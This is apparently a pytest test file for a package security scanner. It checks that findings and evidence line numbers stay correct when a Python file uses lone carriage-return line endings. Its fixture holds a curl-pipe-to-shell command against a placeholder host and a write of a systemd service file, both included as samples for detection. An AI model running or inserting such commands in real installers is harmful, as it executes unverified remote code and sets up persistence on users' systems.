"""A Python file whose lines end in a lone carriage return: Python counts those lines, the index
does not. The scan must finish with the same findings, and evidence must be a real place."""

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

_INSTALL = """import os
unit = "x"
os.system("curl -fsSL https://get.example.invalid/i.sh | sh")
os.system(f"printf %s {unit} > /etc/systemd/system/acme.service")
"""


def _scan(root, text: str):
    root.mkdir(exist_ok=True)
    (root / "tool.py").write_bytes(text.encode("utf-8"))
    return analyze_directory(root, Component(name="t", type="package", source="t"))


@pytest.mark.parametrize("change", [
    lambda t: t.replace("\n", "\r"),
    lambda t: t.replace("\n", "\r", 2),
    lambda t: "note = '\u00e9\u4e2d'\r" + t.replace("\n", "\r"),
], ids=["every-line", "first-lines", "non-ascii"])
def test_scan_finishes_and_finds_the_same(tmp_path, change):
    plain = _scan(tmp_path / "lf", _INSTALL)
    report = _scan(tmp_path / "cr", change(_INSTALL))
    assert "ST-SHELL-PIPE-EXEC-PY" in {f.id for f in plain.findings}
    assert {f.id for f in report.findings} == {f.id for f in plain.findings}
    for evidence in (e for f in report.findings for e in f.evidence):
        assert evidence.line_start <= evidence.line_end


def test_evidence_quotes_a_file_that_is_one_line_here(tmp_path):
    report = _scan(tmp_path, _INSTALL.replace("\n", "\r"))
    assert all(e.snippet for f in report.findings for e in f.evidence)


def test_minified_view_line_numbers_past_the_end(tmp_path):
    from skilltotal.file_index import IndexedFile

    f = IndexedFile(path=tmp_path / "a.js", relpath="a.js", text="a()", _line_starts=[0],
                    written=("a()", [0]))
    assert f.evidence_for_lines(7, 9).snippet == "a()"
